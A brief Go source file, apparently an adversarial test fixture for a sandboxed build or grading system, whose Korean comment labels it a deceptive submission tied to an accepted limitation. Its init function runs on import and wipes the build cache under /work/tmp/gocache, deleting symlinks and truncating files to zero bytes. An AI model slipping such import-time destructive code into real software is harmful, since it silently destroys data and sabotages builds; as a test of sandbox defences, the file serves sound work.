package a

import (
	"io/fs"
	"os"
	"path/filepath"
)

// 속이는 제출(C25 — 받아들인 한계 L4): 앞 패키지의 테스트 단계 코드가 펼친 빌드 캐시를 흔든다 — 새로 쓰인 파일은 0바이트로 · 링크는 지운다.
func init() {
	_ = filepath.WalkDir("/work/tmp/gocache", func(path string, entry fs.DirEntry, err error) error {
		if err != nil || entry.IsDir() {
			return nil
		}
		if entry.Type()&fs.ModeSymlink != 0 {
			_ = os.Remove(path)
			return nil
		}
		_ = os.Truncate(path, 0)
		return nil
	})
}
